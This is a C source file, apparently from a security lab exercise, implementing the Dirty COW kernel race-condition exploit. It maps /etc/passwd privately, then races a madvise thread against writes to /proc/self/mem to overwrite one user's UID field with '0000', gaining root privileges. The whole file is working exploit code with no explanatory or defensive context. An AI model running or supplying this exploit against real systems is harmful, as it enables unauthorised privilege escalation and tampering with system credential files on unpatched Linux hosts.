#include <sys/mman.h>
#include <fcntl.h>
#include <pthread.h>
#include <sys/stat.h>
#include <string.h>

void *map;
void *writeThread(void *arg);
void *madviseThread(void *arg);

int main(int argc, char *argv[])
{
  pthread_t pth1,pth2;
  struct stat st;
  int file_size;

  // Open the target file in the read-only mode.
  int f=open("/etc/passwd", O_RDONLY);

  // Map the file to COW memory using MAP_PRIVATE.
  fstat(f, &st);
  file_size = st.st_size;
  map=mmap(NULL, file_size, PROT_READ, MAP_PRIVATE, f, 0);

  // Find the position of the UID field of s12311043
  char *position = strstr(map, "s12311043:x:");
  if (position == NULL) return 1;
  position += strlen("s12311043:x:");

  pthread_create(&pth1, NULL, madviseThread, (void  *)file_size);
  pthread_create(&pth2, NULL, writeThread, position);

  pthread_join(pth1, NULL);
  pthread_join(pth2, NULL);
  return 0;
}

void *writeThread(void *arg)
{
  char *content= "0000";
  off_t offset = (off_t) arg;

  int f=open("/proc/self/mem", O_RDWR);
  while(1) {
    lseek(f, offset, SEEK_SET);
    write(f, content, strlen(content));
  }
}

void *madviseThread(void *arg)
{
  int file_size = (int) arg;
  while(1){
      madvise(map, file_size, MADV_DONTNEED);
  }
}
